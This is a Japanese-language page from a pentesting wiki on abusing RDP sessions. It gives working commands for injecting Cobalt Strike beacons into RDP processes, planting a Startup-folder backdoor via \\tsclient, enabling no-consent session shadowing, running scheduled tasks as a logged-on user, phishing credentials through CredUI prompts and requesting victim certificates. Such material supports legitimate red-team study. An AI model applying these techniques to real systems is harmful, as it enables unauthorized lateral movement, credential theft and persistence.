# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>RDPセッションの悪用

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>RDP プロセスへのインジェクション

**外部グループ**が現在のドメイン内の**コンピューター**に対する**RDPアクセス権**を持っている場合、そのコンピューターを侵害した攻撃者は、グループのメンバーが接続してくるのを待つことができます。

ユーザーがRDP経由で接続すると、**攻撃者はそのユーザーのセッションに横展開し**、外部ドメインにおけるユーザーの権限を悪用できます。

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

[**このページ**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)で、**他のツールを使ってセッションを奪取する別の方法**を確認してください。

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>セッション間認証リレー

同じホスト上で低い権限のシェルを持っている場合、別ドメインユーザーが所有する**アクティブなコンソールまたはRDPセッション**も手掛かりになります。DCOMのセッション間アクティベーションにより、その対話型セッション内の適切なCOMサーバーに認証を行わせることができ、RemotePotato0やKrbRelayなどのツールでその認証を取得または中継できます。ログオンユーザーがドメイン管理者である必要はありません。gMSAの管理対象パスワードを読み取る権限など、範囲が限定されたディレクトリ権限だけでも、さらなる横展開に十分な場合があります。<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

まず、`query user`、`qwinsta`、または既存のwinPEASセッション一覧から、セッションIDとユーザーIDを確認します。これらはリレー経路の証拠ではなく、**候補**として扱ってください。COMクラス、偽装と認証のレベル、セッションへのアクセス可否、ファイアウォール/OXIDのルーティング、対象プロトコルの保護、ログオン主体の実効権限がすべて影響します。KrbRelayでは、セッション間のLDAP、HTTP、SMB、NTLMの例が説明されていますが、これらの経路はバージョンや構成に依存します。LDAPチャネルバインディングも、ターゲット側でリレーを阻止する要因です。特に、RemotePotato0プロジェクトによると、元のRPCからLDAPへのエクスプロイトシナリオは2022年に修正されています。目に見えるセッションだけから、LDAPリレーが成功すると判断しないでください。<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

ユーザーが**RDPでマシンに接続**し、そこでは**攻撃者**がそのユーザーを**待ち構えて**いる場合、攻撃者は**ユーザーのRDPセッションにビーコンを注入**できます。また、RDP接続時に**被害者がドライブをマウントしていた**場合、**攻撃者はそのドライブにアクセスできます**。

この場合、**被害者**の**元のコンピューター**の**侵害**を試み、**スタートアップフォルダー**に**バックドア**を書き込むことができます。

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>RDPシャドウイング

被害者がすでに**アクティブなRDPセッション**を持つホストで**ローカル管理者**であれば、パスワードを盗んだりLSASSをダンプしたりせずに、**そのデスクトップを表示・操作**できる場合があります。<sup>[[1]](#references)</sup>

これは、次の場所に保存されている**リモートデスクトップサービスのシャドウイング**ポリシーによって異なります。<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

注目すべき値：

- `0`: Disabled
- `1`：`EnableInputNotify`（操作可能、ユーザーの承認が必要）
- `2`：`EnableInputNoNotify`（操作可能、**ユーザーの承認は不要**）
- `3`: `EnableNoInputNotify`（表示のみ、ユーザーの承認が必要）
- `4`: `EnableNoInputNoNotify`（表示のみ、**ユーザーの承認は不要**）

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

RDPで接続した特権ユーザーが、ロック解除されたデスクトップ、KeePassセッション、MMCコンソール、ブラウザーセッション、または管理者シェルを開いたままにしている場合に、特に有用です。

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>ログオンユーザーとしてのスケジュールタスク

**ローカル管理者**であり、対象ユーザーが**現在ログオン中**であれば、タスクスケジューラを使って、**そのユーザーのパスワードなしで、そのユーザーとしてコードを実行**できます。<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

これにより、被害者の既存のログオンセッションを実行手段として利用できます：

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- ユーザーが**ログオンしていない**場合、そのユーザーとして実行するタスクの作成には、通常Windowsでパスワードが必要です。
- ユーザーが**ログオンしている**場合、タスクは既存のログオンコンテキストを再利用できます。
- これは、LSASSに触れることなく、被害者のセッション内でGUI操作を実行したり、バイナリを起動したりする実用的な方法です。

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>被害者のセッションからCredUIプロンプトを悪用する

**被害者の対話型デスクトップ内で**実行できるようになったら（たとえば**Shadow RDP**や**そのユーザーとして実行されるスケジュールタスク**を利用して）、CredUI APIを使って**本物のWindows資格情報プロンプト**を表示し、被害者が入力した資格情報を取得できます。<sup>[[1]](#references)</sup>

関連するAPI：

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

典型的な流れ：

1. 被害者のセッションでバイナリを起動する。
2. 現在のドメインのブランディングに一致するドメイン認証プロンプトを表示する。
3. 返された認証バッファーを展開する。
4. 入力された資格情報を検証し、正しい資格情報が入力されるまで必要に応じてプロンプトを繰り返す。

プロンプトは偽のHTMLフォームではなく標準のWindows APIによって表示されるため、**ホスト上でのフィッシング**に有用です。

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>被害者のコンテキストでPFXを要求する

同じ**ユーザーとしてのスケジュールタスク**という手段を使って、**ログオン中の被害者として証明書/PFXを要求**できます。その証明書は後に、そのユーザーとしての**AD認証**に使用でき、パスワードの窃取を完全に回避できます。<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

大まかな流れ:

1. 被害者がログオンしているホストで**ローカル管理者**権限を取得する。
2. **スケジュールタスク**を使って、被害者として登録/エクスポート処理を実行する。
3. 生成された**PFX**をエクスポートします。
4. このPFXをPKINIT／証明書ベースのAD認証に使用します。

その後の悪用については、AD CSのページを参照してください。

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [SensePost - フラットなネットワークから、階層化モデルによるロックダウンされたドメインへ](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – `mstsc`のシャドウセッション オプション](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - Shadow RDPプラグイン PR #465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - schtask_asモジュール](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - スケジュールされたタスク経由でPFXを要求する PR #908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - セッション間のDCOMアクティベーションと現在の制限事項](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - セッション間リレーの例とCLSIDの要件](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - query sessionコマンド](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - ms-DS-GroupMSAMembership属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - LDAPチャネルバインディングとリレー保護](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
